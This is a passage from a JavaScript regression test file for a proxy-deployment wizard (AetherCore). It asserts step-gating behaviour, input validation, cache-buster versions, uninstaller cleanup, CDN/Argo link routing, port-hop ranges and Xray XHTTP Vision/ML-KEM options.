assert.equal(v12Diag.errors.filter((e) => v12Diag.portConflicts.indexOf(e) < 0).length, 0, 'The conflict must be the only error, so the Step 4 gate lets it through');
// v13 supersedes the v12 gate: a conflict plus another error (Naive
// under self-signed) also used to block Step 4 entry, but that error is
// only fixable in Step 2 / Step 1 — the same deadlock shape. Entering
// Step 4 now never hard-blocks on any validation error; only Step 5 does.
const v12State2 = AC.defaultState();
v12State2.serverIp = '203.0.113.10';
v12State2.selectedProtocols = ['xr-vless-reality', 'xr-xhttp-tls', 'sb-naive'];
v12State2.protoConfig = { 'xr-vless-reality': { port: 443 }, 'xr-xhttp-tls': { port: 443 } };
const v12Diag2 = AC.validate(v12State2);
assert.equal(v12Diag2.portConflicts.length, 1, 'Conflict + Naive must still list exactly one port conflict');
assert.ok(v12Diag2.errors.filter((e) => v12Diag2.portConflicts.indexOf(e) < 0).length > 0, 'Conflict + Naive must still have a non-port error (still a hard error at Step 5)');
const v12WizardSrc = fs.readFileSync(path.join(ROOT, 'web/js/wizard.js'), 'utf8');
assert.ok(!/blocking = \(step === 4\)/.test(v12WizardSrc), 'v13: Wizard.go must no longer filter a Step 4 blocking set');
assert.ok(!v12WizardSrc.includes('端口冲突到第 4 步改'), 'v13: the v12 Step-4-only port-conflict warning is replaced by the general warning');
assert.ok(v12WizardSrc.includes('先到第 4 步改，第 5 步生成前须修好'), 'Entering Step 4 with errors must warn where to fix them');
assert.ok(v12WizardSrc.includes('请先修正配置错误'), 'Step 5 generation must still hard-block on any error, including port conflicts');
assert.ok(v12WizardSrc.includes('部署配置已生成'), 'Entering Step 5 must give visible feedback that generation ran');
assert.ok(v12WizardSrc.includes('部署配置已重新生成'), 'Re-clicking generate on Step 5 must give visible feedback too');
const v12Changelog = fs.readFileSync(path.join(ROOT, 'CHANGELOG.md'), 'utf8');
assert.ok(v12Changelog.slice(v12Changelog.indexOf('## [Unreleased]'), v12Changelog.indexOf('## [1.4.4]')).includes('Port-Conflict Deadlock'), 'Unreleased section must record the v12 port-conflict deadlock fix');

// 19. v13: why v12 never took effect live, and the same deadlock for
// other errors. (a) web/index.html referenced every script as ?v=1.5.6
// since v4 — v12 changed wizard.js/validator.js but the URL was
// identical, so browsers kept serving cached pre-v12 JS. The
// cache-buster must move on every script change. (b) The LE/ACME
// "fill in a domain" error is only fixable in Step 1, yet it blocked
// 3 -> 4 while 1 -> 2 and 2 -> 3 never ran the gate at all — the
// calibre was inconsistent. Entering Step 4 now never blocks.
const v13Index = fs.readFileSync(path.join(ROOT, 'web/index.html'), 'utf8');
assert.ok(!v13Index.includes('?v=1.5.6'), 'No asset may still reference the stale ?v=1.5.6 cache-buster');
assert.ok(v13Index.includes('js/wizard.js?v=1.5.37'), 'wizard.js must be referenced with the bumped ?v=1.5.37 cache-buster');
assert.ok(v13Index.includes('js/validator.js?v=1.5.37'), 'validator.js must be referenced with the bumped ?v=1.5.37 cache-buster');
const v13AcmeState = AC.defaultState();
v13AcmeState.serverIp = '203.0.113.10';
v13AcmeState.selectedProtocols = ['xr-vless-reality'];
v13AcmeState.features.cert.type = 'acme';
v13AcmeState.features.cert.provider = 'http';
v13AcmeState.domain = '';
const v13AcmeDiag = AC.validate(v13AcmeState);
assert.ok(v13AcmeDiag.errors.some((e) => e.includes('Let\'s Encrypt')), 'ACME with no domain must still be a hard error (at Step 5)');
assert.ok(!/step === 4 && fromStep/.test(v12WizardSrc), 'Wizard.go must not gate Step 4 entry on validation at all any more');
assert.ok(v12Changelog.slice(v12Changelog.indexOf('## [Unreleased]'), v12Changelog.indexOf('## [1.4.4]')).includes('Step-4 Entry Never Blocks'), 'Unreleased section must record the v13 Step-4 / cache-buster fix');

// 20. v13 (second batch): the ops-command lists and `aether del`.
// (a) The Step-5 UI card listed only 6 commands, in a different order
// from the README — it must now list all 9, in README order. (b) The
// README `aether upgrade` line had a stray leading space pushing its
// `#` comment one column out — all 9 `#` comments must align, and
// `aether restart` (already in the CLI + its help text, no new logic)
// must be in both lists. (c) `aether del` left the cloudflared binary,
// the ~/.acme.sh install (DNS API token + renewal cron) and the marker
// dir behind — all three must now be cleaned. (v20.14 removed the
// whole ownership-marker family: del deletes everything
// unconditionally, no marker guards anywhere — see §59.)
const v13Card = v13Index.slice(v13Index.indexOf('部署后常用运维命令'), v13Index.indexOf('</section>', v13Index.indexOf('部署后常用运维命令')));
const v13CardOrder = ['aether status', 'aether nodes', 'aether sub', 'aether sub-reset', 'aether warp selective', 'aether update', 'aether upgrade', 'aether restart', 'aether cmd', 'aether del'];
let v13Prev = -1;
for (const cmd of v13CardOrder) {
  const pos = v13Card.indexOf(cmd);
  assert.ok(pos > v13Prev, `UI ops card must list ${cmd} in README order`);
  v13Prev = pos;
}
assert.ok(!v13Card.includes('aether argo'), 'UI ops card lists the 10 README commands only (argo stays CLI-only)');
const v13Readme = fs.readFileSync(path.join(ROOT, 'README.md'), 'utf8');
const v13ReadmeBlock = v13Readme.slice(v13Readme.indexOf('```bash'), v13Readme.indexOf('```', v13Readme.indexOf('```bash') + 7));
const v13ReadmeCmds = v13ReadmeBlock.split('\n').filter((l) => l.startsWith('aether '));
assert.equal(v13ReadmeCmds.length, 10, 'README ops block must list exactly 10 commands');
assert.ok(!v13ReadmeBlock.split('\n').some((l) => l.startsWith(' ')), 'No README ops line may carry a leading space');
const v13HashCols = v13ReadmeCmds.map((l) => l.indexOf('#'));
assert.ok(v13HashCols.every((c) => c === v13HashCols[0]), 'All README ops # comments must align in one column');
v13Prev = -1;
for (const cmd of v13CardOrder) {
  const pos = v13ReadmeBlock.indexOf(cmd);
  assert.ok(pos > v13Prev, `README ops block must list ${cmd} in the same order as the UI card`);
  v13Prev = pos;
}
assert.ok(v13ReadmeBlock.includes('aether restart         # 重启全部服务'), 'README must list aether restart as restarting all services');
const v13Cli = fs.readFileSync(path.join(ROOT, 'server/aether-cli.sh'), 'utf8');
const v13Del = v13Cli.slice(v13Cli.indexOf('del|uninstall)'), v13Cli.indexOf('[OK] AetherCore 已完整卸载'));
assert.ok(v13Del.includes('rm -f /usr/local/bin/cloudflared'), 'del must remove the cloudflared binary');
assert.ok(v13Del.includes('rm -rf "$HOME/.acme.sh"'), 'del must remove the ~/.acme.sh install (DNS API token)');
assert.ok(v13Del.includes("grep -v 'acme.sh'"), 'del must also drop the acme.sh renewal cron entry');
assert.ok(v13Del.includes('rm -rf "$HOME/.acme.sh" /usr/local/share/aethercore'), 'del must rm -rf the legacy marker dir');
assert.ok(!v13Del.includes('rmdir /usr/local/share/aethercore'), 'del must not leave the marker dir behind when non-empty');
assert.ok(!v13Del.includes('owns-'), 'del must not guard any removal behind ownership markers');
assert.ok(v13Del.includes('rm -rf /usr/local/xray /usr/local/bin/xray'), 'del must remove Xray unconditionally');
assert.ok(v13Del.includes('rm -f /usr/local/bin/sing-box'), 'del must remove Sing-box unconditionally');
assert.ok(v13Cli.includes('aether restart         重启全部服务'), 'CLI help must already list aether restart (no new CLI logic was added for it)');
assert.ok(v12Changelog.slice(v12Changelog.indexOf('## [Unreleased]'), v12Changelog.indexOf('## [1.4.4]')).includes('Ops-Command Lists Complete'), 'Unreleased section must record the v13 ops-list / del fix');

// 21. v14: Step-1 live-verification fixes (2026-12-10, six issues).
// (1) Step-1 field errors must block 1 -> 2 but nothing else new:
// invalid VPS IP / domain / CDN / repo slug are step1Errors; valid
// values are not. The Wizard.go gate runs only on 1 -> 2; entering
// Step 4 still never gates (v13, re-asserted here) and Step 5 still
// hard-blocks on the full list.
const v14Index = fs.readFileSync(path.join(ROOT, 'web/index.html'), 'utf8');
const v14BadIp = AC.defaultState();
v14BadIp.serverIp = '999.999.999.999';
const v14BadIpDiag = AC.validate(v14BadIp);
assert.ok(v14BadIpDiag.step1Errors.some((e) => e.includes('VPS 公网 IP')), '999.999.999.999 must be a Step-1 error');
const v14Good = AC.defaultState();
v14Good.serverIp = '203.0.113.10';
v14Good.domain = 'node.example.com';
v14Good.cdnIp = '162.159.82.8';
v14Good.repoSlug = 'VeloxSpace/AetherCore';
assert.equal(AC.validate(v14Good).step1Errors.length, 0, 'Valid Step-1 values must produce no Step-1 errors');
// (2) CDN validation: garbage rejected, IPv4/IPv6/domain accepted,
// empty allowed (same calibre as the VPS IP box).
const v14CdnBad = AC.defaultState();
v14CdnBad.cdnIp = '!!! not valid !!!';
const v14CdnBadDiag = AC.validate(v14CdnBad);
assert.ok(v14CdnBadDiag.errors.some((e) => e.includes('优选 IP')), 'CDN garbage must be a hard error');
assert.ok(v14CdnBadDiag.step1Errors.some((e) => e.includes('优选 IP')), 'CDN garbage must be a Step-1 error (blocks 1 -> 2)');
for (const okCdn of ['104.16.0.0', '2606:4700:4700::1111', 'cdn.example.com']) {
  const s = AC.defaultState(); s.cdnIp = okCdn;
  assert.ok(!AC.validate(s).errors.some((e) => e.includes('优选 IP')), `CDN value ${okCdn} must pass validation`);
}
const v14CdnEmpty = AC.defaultState();
assert.equal(AC.validate(v14CdnEmpty).step1Errors.length, 0, 'Empty CDN must not be an error');
const v14BadRepo = AC.defaultState();
v14BadRepo.repoSlug = 'not a repo';
assert.ok(AC.validate(v14BadRepo).step1Errors.some((e) => e.includes('GitHub 仓库')), 'Invalid repo slug must be a Step-1 error');
const v14WizardSrc = fs.readFileSync(path.join(ROOT, 'web/js/wizard.js'), 'utf8');
assert.ok(/fromStep === 1 && step === 2/.test(v14WizardSrc), 'Wizard.go must gate 1 -> 2 on Step-1 errors');
assert.ok(v14WizardSrc.includes('diag1.step1Errors'), 'The 1 -> 2 gate must read the step1Errors list');
assert.ok(v14WizardSrc.includes('请先修正第 1 步'), 'The 1 -> 2 block must toast where to fix it');
assert.ok(!/fromStep === 1 && step === 3/.test(v14WizardSrc) && !/fromStep === 1 && step === 4/.test(v14WizardSrc), 'The Step-1 gate must apply to 1 -> 2 only');
assert.ok(v14WizardSrc.includes('先到第 4 步改，第 5 步生成前须修好'), 'Entering Step 4 must still only warn (v13 behaviour kept)');
// (3) Theme: label names the CURRENT theme; init normalizes the
// stored value; a head script applies the saved theme before paint.
const v14ThemeSrc = fs.readFileSync(path.join(ROOT, 'web/js/theme.js'), 'utf8');
assert.ok(v14ThemeSrc.includes("lbl.textContent = theme === 'dark' ? '曜石黑' : '极简白'"), 'Theme label must name the current theme (dark -> 曜石黑, light -> 极简白)');
assert.ok(v14ThemeSrc.includes("if (saved !== 'dark') saved = 'light';"), 'Theme.init must normalize any stored value to dark/light');
assert.ok(v14ThemeSrc.includes("AetherCore.icon(theme === 'dark' ? 'sun' : 'moon')"), 'Theme icon must still show the switch target');
assert.ok(v14Index.includes('<span id="theme-label">极简白</span>'), 'Initial button label must match the initial light theme');
assert.ok(v14Index.includes("localStorage.getItem('ac-theme')==='dark'?'dark':'light'"), 'A head script must apply the saved theme before first paint');
// (4) AC_PROTOS: intuitive names resolve where unambiguous; the
// import box shows a copyable example; ambiguous names are rejected
// with that example, not silently mapped to one core.
const v14Alias = AC.generators.cmdline.importCommand('AC_PROTOS="hy2:8443,tuic:9443"');
assert.ok(v14Alias.ok, 'AC_PROTOS with hy2/tuic aliases must import');
assert.deepEqual(AC.state.selectedProtocols, ['sb-hysteria2', 'sb-tuic'], 'hy2/tuic must resolve to sb-hysteria2/sb-tuic');
const v14Alias2 = AC.generators.cmdline.importCommand('AC_PROTOS="vless-ws:8881,xhttp-tls:8444"');
assert.ok(v14Alias2.ok, 'AC_PROTOS with vless-ws/xhttp-tls aliases must import');
assert.deepEqual(AC.state.selectedProtocols, ['xr-vless-ws', 'xr-xhttp-tls'], 'vless-ws/xhttp-tls must resolve to the Xray ids');
const v14Amb = AC.generators.cmdline.importCommand('AC_PROTOS="vless-reality:443"');
assert.ok(!v14Amb.ok, 'Ambiguous vless-reality (two cores) must not silently pick one');
assert.ok(v14Amb.error.includes('AC_PROTOS="xr-vless-reality:443,sb-hysteria2:8443"'), 'Ambiguous-name rejection must show the copyable example');
const v14Unknown = AC.generators.cmdline.importCommand('AC_PROTOS="not-a-proto:443"');
assert.ok(!v14Unknown.ok && v14Unknown.error.includes('未识别的协议'), 'Unknown protocol names must be rejected by name');
assert.ok(v14Index.includes('AC_PROTOS="xr-vless-reality:443,sb-hysteria2:8443"'), 'Import box must show the copyable AC_PROTOS example');
// (5) Prefix placeholder: the only Step-1 text box that lacked one.
assert.ok(/id="f-node-prefix"[^>]*placeholder="例如 Aether"/.test(v14Index), 'Node-prefix box must have a placeholder like the other Step-1 boxes');
// (6) Rail summary: IP, domain, CDN, prefix, versions, switches.
for (const id of ['rail-ip', 'rail-ipmode', 'rail-domain', 'rail-cdn', 'rail-prefix', 'rail-versions', 'rail-switches']) {
  assert.ok(v14Index.includes('id="' + id + '"'), `Rail must have a ${id} row`);
}
const v14RailSrc = fs.readFileSync(path.join(ROOT, 'web/js/rail.js'), 'utf8');
for (const id of ['rail-ip', 'rail-ipmode', 'rail-domain', 'rail-cdn', 'rail-prefix', 'rail-versions', 'rail-switches']) {
  assert.ok(v14RailSrc.includes("setT('" + id + "'"), `Rail.render must set ${id}`);
}
assert.ok(v14RailSrc.includes("s.serverIp || '—'"), 'Unset VPS IP must show —, never an invented value');
// Step-4 card: effective connection address + SNI, read-only. The
// host is tagged with its source (CDN preferred IP/domain) so it can
// never be mistaken for the VPS IP, and the VPS IP and the listen port
// are shown alongside whenever they differ from what the client dials.
const v14UiSrc = fs.readFileSync(path.join(ROOT, 'web/js/ui.js'), 'utf8');
assert.ok(v14UiSrc.includes('clientHostFor(p, cfg, st)'), 'Step-4 card must show the effective connection host');
assert.ok(v14UiSrc.includes('clientPortFor(p, cfg, st)'), 'Step-4 card must show the effective connection port');
assert.ok(v14UiSrc.includes('clientSniFor(p, cfg, st)'), 'Step-4 card must show the SNI read-only');
assert.ok(v14UiSrc.includes('（优选 IP）') && v14UiSrc.includes('（优选域名）'), 'Step-4 card must tag the host as the CDN preferred IP/domain');
assert.ok(v14UiSrc.includes("line += ' · VPS IP：' + st.serverIp"), 'Step-4 card must also show the VPS IP when it differs from the connection host');
assert.ok(v14UiSrc.includes("line += ' · 监听端口：' + listenPort"), 'Step-4 card must also show the listen port when it differs from the client port');
// Cache-buster: every script change moves it; nothing may still point
// at the v13 version.
assert.ok(!v14Index.includes('?v=1.5.8'), 'No asset may still reference the stale ?v=1.5.8 cache-buster');
assert.ok(v14Index.includes('js/wizard.js?v=1.5.37'), 'wizard.js must be referenced with the bumped ?v=1.5.37 cache-buster');
assert.ok(v14Index.includes('js/validator.js?v=1.5.37'), 'validator.js must be referenced with the bumped ?v=1.5.37 cache-buster');
assert.ok(v14Index.includes('js/theme.js?v=1.5.37'), 'theme.js must be referenced with the bumped ?v=1.5.37 cache-buster');
assert.ok(v14Index.includes('js/rail.js?v=1.5.37'), 'rail.js must be referenced with the bumped ?v=1.5.37 cache-buster');
assert.ok(v14Index.includes('js/generators/cmdline.js?v=1.5.37'), 'cmdline.js must be referenced with the bumped ?v=1.5.37 cache-buster');
assert.ok(v14Index.includes('js/ui.js?v=1.5.37'), 'ui.js must be referenced with the bumped ?v=1.5.37 cache-buster');
const v14Changelog = fs.readFileSync(path.join(ROOT, 'CHANGELOG.md'), 'utf8');
assert.ok(v14Changelog.slice(v14Changelog.indexOf('## [Unreleased]'), v14Changelog.indexOf('## [1.4.4]')).includes('Step-1 Validation Blocks Next (v14)'), 'Unreleased section must record the v14 Step-1 fix');

// 22. v15: CDN preferred IP only lands on the Argo node (live bug,
// 2026-12-11). Filling Step-1 CDN 162.159.82.8 rewrote every supportsCDN
// protocol to 162.159.82.8:443 — Step 4 shows a different listen port per
// protocol, but Step 5 generated all-443, all-preferred-IP links, and the
// four TLS ones all failed on the real machine (V2rayN -1, Throne the
// same, Clash Timeout) while every direct VPS-IP node passed. Pan's rule:
// the preferred IP lands on the Argo node only; every other TLS node
// stays direct, and the certificate decides how it is reached.
// (a) The reroute branches are gone from the registry: no
// supportsCDN/CDN branch in clientHostFor/clientPortFor, and the old
// isBehindArgoOrCdn (which also suppressed the self-signed pin for CDN
// nodes) is renamed Argo-only isBehindArgo everywhere.
const v15RegSrc = fs.readFileSync(path.join(ROOT, 'web/js/protocols/registry.js'), 'utf8');
assert.ok(!v15RegSrc.includes('supportsCDN && state.cdnIp'), 'registry.js must no longer reroute on supportsCDN + cdnIp');
assert.ok(!v15RegSrc.includes('isBehindArgoOrCdn'), 'isBehindArgoOrCdn must be gone (Argo-only isBehindArgo replaces it)');
assert.ok(v15RegSrc.includes('AC.isBehindArgo = function'), 'registry.js must define the Argo-only isBehindArgo');
for (const rel of ['web/js/protocols/xray/cdn.js', 'web/js/protocols/singbox/edge.js']) {
  assert.ok(!fs.readFileSync(path.join(ROOT, rel), 'utf8').includes('isBehindArgoOrCdn'), `${rel} must not reference isBehindArgoOrCdn any more`);
}
// (b) Self-signed + CDN filled: the four non-Argo TLS nodes stay direct
// on their own Step-4 ports, only the Argo target gets cdnIp:443.
// State mirrors Pan's live one: VPS 203.0.113.10, CDN 162.159.82.8,
// self-signed, Argo temp targeting xr-vless-ws on its 8881 port.
const v15State = AC.defaultState();
v15State.serverIp = '203.0.113.10';
v15State.cdnIp = '162.159.82.8';
v15State.features.argo.enabled = true;
v15State.features.argo.type = 'temp';
v15State.features.argo.targetProto = 'xr-vless-ws';
v15State.features.argo.port = 8881;
v15State.selectedProtocols = ['xr-xhttp-tls', 'xr-vless-ws', 'xr-vless-grpc', 'xr-vmess-ws', 'sb-vmess-ws'];
v15State.protoConfig = {
  'xr-xhttp-tls': { port: 8444 }, 'xr-vless-ws': { port: 8881 },
  'xr-vless-grpc': { port: 2083 }, 'xr-vmess-ws': { port: 2053 },
  'sb-vmess-ws': { port: 8880 }
};
AC.ensureAllProtoDefaults(v15State);
const v15Direct = { 'xr-xhttp-tls': 8444, 'xr-vless-grpc': 2083, 'xr-vmess-ws': 2053, 'sb-vmess-ws': 8880 };
for (const id of Object.keys(v15Direct)) {
  const proto = AC.getProto(id);
  const cfg = v15State.protoConfig[id];
  assert.equal(AC.clientHostFor(proto, cfg, v15State), '203.0.113.10', `${id} must dial the VPS IP, not the CDN preferred IP`);
  assert.equal(AC.clientPortFor(proto, cfg, v15State), v15Direct[id], `${id} must dial its own Step-4 port ${v15Direct[id]}, not 443`);
  assert.equal(AC.isBehindArgo(proto, cfg, v15State), false, `${id} is not the Argo target`);
}
assert.equal(AC.clientHostFor(AC.getProto('xr-vless-ws'), v15State.protoConfig['xr-vless-ws'], v15State), '162.159.82.8', 'The Argo target alone must dial the CDN preferred IP');
assert.equal(AC.clientPortFor(AC.getProto('xr-vless-ws'), v15State.protoConfig['xr-vless-ws'], v15State), 443, 'The Argo target alone must dial 443');
assert.equal(AC.isBehindArgo(AC.getProto('xr-vless-ws'), v15State.protoConfig['xr-vless-ws'], v15State), true, 'xr-vless-ws must be the Argo target in this state');
// (c) Node links (aggregate): the same split, in the generated links.
const v15Links = AC.generators.nodeLinks.generate(v15State);
for (const id of Object.keys(v15Direct)) {
  const link = v15Links.find((x) => x.id === id).link;
  // VMess links are base64 JSON, so the address is only visible decoded.
  const plain = link.startsWith('vmess://') ? JSON.stringify(JSON.parse(AC.base64Decode(link.slice(8)))) : link;
  assert.ok(plain.includes('203.0.113.10') && plain.includes(String(v15Direct[id])), `${id} link must be VPS IP:${v15Direct[id]}, got ${plain.slice(0, 80)}`);
  assert.ok(!plain.includes('162.159.82.8'), `${id} link must not contain the CDN preferred IP`);
}
const v15ArgoLink = v15Links.find((x) => x.id === 'xr-vless-ws').link;
assert.ok(v15ArgoLink.includes('162.159.82.8:443'), `Argo link must be CDN preferred IP:443, got ${v15ArgoLink.slice(0, 80)}`);
// Direct self-signed nodes get their trust pin back: VLESS links carry
// pcs=, VMess links carry only allowInsecure as a boolean (v20; the CDN branch
// used to suppress both, which is part of why the live nodes failed).
assert.ok(v15Links.find((x) => x.id === 'xr-xhttp-tls').link.includes('pcs=__CERT_SHA256__'), 'Direct self-signed XR-XHTTP-TLS link must carry pcs=');
assert.ok(v15Links.find((x) => x.id === 'xr-vless-grpc').link.includes('pcs=__CERT_SHA256__'), 'Direct self-signed XR-gRPC link must carry pcs=');
assert.ok(!v15ArgoLink.includes('pcs='), 'The Argo link must not carry pcs= (Cloudflare terminates its TLS)');
for (const id of ['xr-vmess-ws', 'sb-vmess-ws']) {
  const vm = JSON.parse(AC.base64Decode(v15Links.find((x) => x.id === id).link.slice(8)));
  assert.equal(vm.add, '203.0.113.10', `${id} VMess link must dial the VPS IP`);
  assert.equal(vm.port, String(v15Direct[id]), `${id} VMess link must dial its own port`);
  assert.ok(vm.allowInsecure === true && !('insecure' in vm), `${id} VMess link must carry only allowInsecure as boolean under self-signed (v20)`);
}
// (d) Clash and sing-box subscriptions follow the same rule — the fix
// is central, but all three generators are asserted so a per-generator
// override cannot silently reintroduce the reroute.
for (const id of Object.keys(v15Direct)) {
  const proto = AC.getProto(id);
  const clash = proto.buildClash(v15State.protoConfig[id], v15State);
  assert.equal(clash.server, '203.0.113.10', `${id} Clash entry must point at the VPS IP`);
  assert.equal(clash.port, v15Direct[id], `${id} Clash entry must use its own port`);
  assert.equal(clash['skip-cert-verify'], true, `${id} Clash entry must skip-verify the self-signed cert`);
}
const v15ClashYaml = AC.generators.clash.generate(v15State);
assert.ok(v15ClashYaml.includes('server: 203.0.113.10'), 'Clash YAML must list the VPS IP as a server');
for (const id of ['xr-vless-ws', 'xr-vless-grpc', 'xr-vmess-ws', 'sb-vmess-ws']) {
  const sb = AC.getProto(id).buildSingboxClient(v15State.protoConfig[id], v15State);
  if (id === 'xr-vless-ws') {
    assert.equal(sb.server, '162.159.82.8', 'Argo sing-box outbound alone must use the CDN preferred IP');
    assert.equal(sb.server_port, 443, 'Argo sing-box outbound alone must use 443');
  } else {
    assert.equal(sb.server, '203.0.113.10', `${id} sing-box outbound must point at the VPS IP`);
    assert.equal(sb.server_port, v15Direct[id], `${id} sing-box outbound must use its own port`);
    assert.equal(sb.tls.insecure, true, `${id} sing-box outbound must mark the self-signed cert insecure`);
  }
}
const v15SbAll = JSON.parse(AC.generators.singboxSub.generate(v15State));
assert.ok(!v15SbAll.outbounds.some((o) => o.server === '162.159.82.8' && o.tag && !o.tag.includes('Argo')), 'Sing-box subscription must not route a non-Argo node via the CDN preferred IP');
// (e) XHTTP security=none stays plain TCP direct even with a CDN value
// filled (the old plainTcp condition flipped it into a TLS link).
// v17: the old assertion also pinned flow=xtls-rprx-vision here, but
// Vision without ML-KEM on XHTTP is rejected by Xray (see §24) —
// with neither the global switch nor the Vision档 on, the plain
// link now carries no flow at all (encryption=none, security=none).
const v15PlainCfg = { port: 8444, uuid: AC.uuid(), security: 'none', path: '/xhttp' };
const v15PlainLink = AC.getProto('xr-xhttp-tls').buildLink(v15PlainCfg, v15State);
assert.ok(v15PlainLink.includes('@203.0.113.10:8444') && v15PlainLink.includes('security=none') && v15PlainLink.includes('encryption=none') && !v15PlainLink.includes('flow='), `security=none XHTTP link must stay plain TCP direct with no Vision flow when ML-KEM is off, got ${v15PlainLink.slice(0, 120)}`);
const v15PlainClash = AC.getProto('xr-xhttp-tls').buildClash(v15PlainCfg, v15State);
assert.equal(v15PlainClash.server, '203.0.113.10', 'security=none XHTTP Clash entry must point at the VPS IP');
assert.equal(v15PlainClash.port, 8444, 'security=none XHTTP Clash entry must use its own port');
assert.equal(v15PlainClash.tls, false, 'security=none XHTTP Clash entry must not enable TLS');
assert.equal(v15PlainClash.flow, undefined, 'security=none XHTTP Clash entry must not carry a Vision flow when ML-KEM is off');
// (f) Card descriptions stop promising CDN routing; cache-buster moves.
for (const id of ['xr-xhttp-tls', 'xr-vless-ws', 'xr-vless-grpc', 'xr-vmess-ws', 'sb-vmess-ws']) {
  assert.ok(!AC.getProto(id).description.includes('CDN 优选') && !AC.getProto(id).description.includes('Cloudflare CDN'), `${id} card must not promise CDN routing any more`);
}
const v15Index = fs.readFileSync(path.join(ROOT, 'web/index.html'), 'utf8');
assert.ok(!v15Index.includes('?v=1.5.9'), 'No asset may still reference the stale ?v=1.5.9 cache-buster');
assert.ok(v15Index.includes('js/protocols/registry.js?v=1.5.37'), 'registry.js must be referenced with the bumped ?v=1.5.37 cache-buster');
const v15Changelog = fs.readFileSync(path.join(ROOT, 'CHANGELOG.md'), 'utf8');
assert.ok(v15Changelog.slice(v15Changelog.indexOf('## [Unreleased]'), v15Changelog.indexOf('## [1.4.4]')).includes('CDN Preferred IP Only Lands on Argo (v15)'), 'Unreleased section must record the v15 CDN/Argo fix');

// §23 (v16): UDP port-hop default range shrinks from 20000-50000
// (30,001 ports — Pan: "一万个太大了") to 20000-21000 (1,001 ports).
// Protocol listen ports stay 4-digit; only the hop range changes.
const v16Fresh = AC.defaultState();
assert.equal(v16Fresh.features.portHop.range, '20000-21000', 'Default port-hop range must be 20000-21000');
assert.equal(AC.presets.stealth.portHop.range, '20000-21000', 'Stealth preset port-hop range must be 20000-21000');
assert.equal(AC.presets.ai_warp.portHop.range, '20000-21000', 'AI/WARP preset port-hop range must be 20000-21000');
for (const rel of ['web/js/state.js', 'web/js/features/port-hop.js', 'web/js/ui.js', 'web/js/validator.js', 'web/index.html']) {
  const src = fs.readFileSync(path.join(ROOT, rel), 'utf8');
  assert.ok(!src.includes('20000-50000'), `${rel} must not still contain the old 20000-50000 default`);
}
assert.ok(fs.readFileSync(path.join(ROOT, 'web/js/app.js'), 'utf8').includes('start + 999'), 'Random hop-range button must generate a 1,000-port range (start + 999), not 10,000');
assert.ok(!fs.readFileSync(path.join(ROOT, 'web/js/app.js'), 'utf8').includes('start + 9999'), 'Random hop-range button must not still generate start + 9999');
assert.ok(fs.readFileSync(path.join(ROOT, 'web/index.html'), 'utf8').includes('value="20000-21000"'), 'Step-3 hop-range input default must be 20000-21000');
assert.ok(fs.readFileSync(path.join(ROOT, 'web/js/validator.js'), 'utf8').includes('20000-21000'), 'Validator example must show the new 20000-21000 range');
// The 1,001 ports split across the three hop protocols and the DNAT
// generator only ever opens sub-ranges inside 20000-21000.
const v16Hop = AC.defaultState();
v16Hop.features.portHop.enabled = true;
v16Hop.selectedProtocols = ['sb-hysteria2', 'sb-tuic', 'xr-xhttp-udp'];
const v16Allocs = AC.features.portHop.allocRanges(v16Hop);
assert.equal(v16Allocs.length, 3, 'Three hop protocols must each get a sub-range');
assert.ok(v16Allocs.every((a) => a.start >= 20000 && a.end <= 21000), 'Every hop sub-range must stay inside 20000-21000');
assert.equal(v16Allocs[v16Allocs.length - 1].end - v16Allocs[0].start + 1, 1001, 'Hop sub-ranges must cover exactly 1,001 ports');
const v16HopSh = AC.features.portHop.generate(v16Hop);
assert.ok(!v16HopSh.includes('50000'), 'Generated DNAT script must not reference the old 50000 end');
const v16Index = fs.readFileSync(path.join(ROOT, 'web/index.html'), 'utf8');
assert.ok(!v16Index.includes('?v=1.5.10'), 'No asset may still reference the stale ?v=1.5.10 cache-buster');
assert.ok(v16Index.includes('js/state.js?v=1.5.37'), 'state.js must be referenced with the bumped ?v=1.5.37 cache-buster');
const v16Changelog = fs.readFileSync(path.join(ROOT, 'CHANGELOG.md'), 'utf8');
assert.ok(v16Changelog.slice(v16Changelog.indexOf('## [Unreleased]'), v16Changelog.indexOf('## [1.4.4]')).includes('Port-Hop Default Range 20000-21000 (v16)'), 'Unreleased section must record the v16 port-hop range change');

// §24 (v17): per-node XHTTP Vision + ML-KEM档 (ax-style) on all
// three XHTTP forms. Legality, per the upstream Xray VLESS docs
// (xtls.github.io): flow=xtls-rprx-vision is allowed only on raw
// TCP + TLS/REALITY, or — with VLESS Encryption enabled — on any
// transport. XHTTP is not raw TCP, so Vision alone on any XHTTP
// form is rejected by Xray; the档 therefore always bundles Vision
// with ML-KEM, never Vision alone. Selecting it auto-enables
// ML-KEM for that node (no trip back to the Step-1 switch); not
// selecting it leaves the node exactly as before.
const v17Base = AC.defaultState();
v17Base.serverIp = '203.0.113.10';
v17Base.domain = 'node.example.com';
v17Base.features.cert.type = 'sslip';
v17Base.selectedProtocols = ['xr-xhttp-tls', 'xr-xhttp-udp', 'xr-xhttp-reality'];
v17Base.protoConfig = {
  'xr-xhttp-tls': { port: 8444, uuid: AC.uuid(), path: '/xhttp', mode: 'auto', security: 'tls', sni: '' },
  'xr-xhttp-udp': { port: 21443, uuid: AC.uuid(), path: '/xhttp-udp', brutalUp: '100 mbps', sni: '' },
  'xr-xhttp-reality': { port: 20443, uuid: AC.uuid(), path: '/xhttp-r', mode: 'auto', dest: 'www.apple.com:443', sni: 'www.apple.com', shortId: 'abcd1234' }
};
assert.equal(AC.needsMlkem(v17Base), false, 'No Vision档 and no global switch must not need ML-KEM keys');
for (const id of ['xr-xhttp-tls', 'xr-xhttp-udp', 'xr-xhttp-reality']) {
  const proto = AC.getProto(id);
  assert.ok(proto.fields.some((f) => f.id === 'vision' && f.type === 'select' && f.options.includes('vision')),
    `${id} must offer a per-node vision field`);
  const cfg = v17Base.protoConfig[id];
  // (a)档 off (default): node unchanged — no flow, encryption none.
  const ibOff = proto.buildInbound(cfg, v17Base);
  assert.equal(ibOff.settings.clients[0].flow, undefined, `${id} without the档 must not carry a Vision flow in its inbound`);
  assert.equal(ibOff.settings.decryption, 'none', `${id} without the档 must keep decryption none`);
  const linkOff = proto.buildLink(cfg, v17Base);
  assert.ok(linkOff.includes('encryption=none') && !linkOff.includes('flow='), `${id} without the档 must keep encryption=none and no flow in its link`);
  assert.equal(proto.buildClash(cfg, v17Base).flow, undefined, `${id} without the档 must not carry a Vision flow in Clash`);
  // (b)档 on: inbound AND link both carry flow=xtls-rprx-vision and
  // the ML-KEM encryption, with the global switch still off.
  const cfgOn = Object.assign({}, cfg, { vision: 'vision' });
  const ibOn = proto.buildInbound(cfgOn, v17Base);
